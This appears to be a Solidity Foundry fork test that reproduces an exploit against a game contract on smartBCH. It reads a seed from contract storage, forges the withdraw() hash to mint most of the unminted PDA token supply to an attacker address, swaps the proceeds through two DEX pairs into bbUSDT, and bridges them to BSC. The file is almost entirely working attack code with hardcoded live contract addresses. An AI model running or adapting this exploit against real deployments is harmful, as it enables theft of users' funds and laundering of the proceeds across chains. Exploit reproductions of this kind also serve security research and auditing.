// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function prank(address) external;
    function deal(address,uint256) external;
    function load(address,bytes32) external view returns (bytes32);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
}
interface IPanda {
    function getMaxSupply() external view returns (uint256);
    function totalSupply() external view returns (uint256);
}
interface IGame {
    function withdraw(address,uint256,uint256,bytes32) external;
}
interface IPair {
    function getReserves() external view returns (uint112,uint112,uint32);
    function swap(uint256,uint256,address,bytes calldata) external;
    function token0() external view returns (address);
    function token1() external view returns (address);
}
interface IRouter {
    function swapExactTokensForTokens(uint,uint,address[] calldata,address,uint) external returns (uint[] memory);
}
contract Ex321LiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant GAME=0x549031e9bf4D7815da3b308Bb0B6C47D57772ba4;
    address constant PDA=0x288B6Ca2eFCF39C9B68052B0088A0cB3f3D3B5f2;
    address constant PAIR=0xa993067343719C4e43dE972F3f86513478cbb3cD;
    address constant WBCH=0x3743eC0673453E5009310C727Ba4eaF7b3a1cc04;
    address constant BBUSDT=0xbbb3700F33fCb64437Dc28A7Beb6b21f5cC76FB9;
    address constant BPAIR=0x8909C0a4Dc8E6029F39590441CB0983aA2F7C81d;
    address constant BROUTER=0x0c1Cb50D5eEd1beA4b4dD62B6368C0CA63AbaC11;
    address constant BRIDGE=0xe35A42B384E7A2b26a6B2CE96BD1657572b601Ea;
    address constant ATK=0x1111111111111111111111111111111111111111;
    function setUp() public { vm.createSelectFork("https://smartbch.greyh.at", 24664615); }
    function _seed() internal view returns (uint256) { return uint256(vm.load(GAME, bytes32(uint256(5)))); }
    function test_full_exit_path() public {
        uint256 seed=_seed(); require(seed==180303,"seed");
        uint256 cap=IPanda(PDA).getMaxSupply()-IPanda(PDA).totalSupply();
        uint256 amount=cap*9/10;
        bytes32 h=keccak256(abi.encode(seed+1,ATK,seed,amount));
        vm.deal(ATK,1 ether);
        vm.prank(ATK);
        IGame(GAME).withdraw(ATK,seed+1,amount,h);
        require(IERC20(PDA).balanceOf(ATK)==amount,"pda minted");
        // swap PDA -> WBCH on MIST pair (standard 0.3% pair)
        (uint112 r0,uint112 r1,)=IPair(PAIR).getReserves();
        uint256 wbchOut=(uint256(amount)*997*uint256(r1))/(uint256(r0)*1000+uint256(amount)*997);
        vm.prank(ATK); IERC20(PDA).transfer(PAIR,amount);
        vm.prank(ATK); IPair(PAIR).swap(0,wbchOut,ATK,"");
        uint256 wbchBal=IERC20(WBCH).balanceOf(ATK);
        emit log_named_uint("WBCH out",wbchBal);
        require(wbchBal>1.9e18,"wbch");
        // swap WBCH -> bbUSDT via BenSwap router
        (uint112 b0,uint112 b1,)=IPair(BPAIR).getReserves();
        emit log_named_uint("BPAIR reserve0",uint256(b0));
        emit log_named_uint("BPAIR reserve1",uint256(b1));
        vm.prank(ATK); IERC20(WBCH).approve(BROUTER,type(uint).max);
        address[] memory path=new address[](2); path[0]=WBCH; path[1]=BBUSDT;
        vm.prank(ATK);
        uint[] memory outs=IRouter(BROUTER).swapExactTokensForTokens(wbchBal,0,path,ATK,block.timestamp+1000);
        uint256 bbBal=IERC20(BBUSDT).balanceOf(ATK);
        emit log_named_uint("bbUSDT out",bbBal);
        require(bbBal>10e18,"bbusdt");
        // bridge out bbUSDT to BSC chainId 56
        vm.prank(ATK); IERC20(BBUSDT).approve(BRIDGE,type(uint).max);
        uint256 preBridge=IERC20(BBUSDT).balanceOf(BRIDGE);
        vm.prank(ATK);
        (bool ok,bytes memory ret)=BRIDGE.call(abi.encodeWithSelector(bytes4(0x5c5b9f8f),BBUSDT,bbBal,uint256(56)));
        require(ok,string(ret));
        emit log_named_uint("bridge bbUSDT before",preBridge);
        emit log_named_uint("bridge bbUSDT after",IERC20(BBUSDT).balanceOf(BRIDGE));
        emit log_named_uint("attacker bbUSDT after bridge",IERC20(BBUSDT).balanceOf(ATK));
    }
    event log_named_uint(string key, uint val);
}
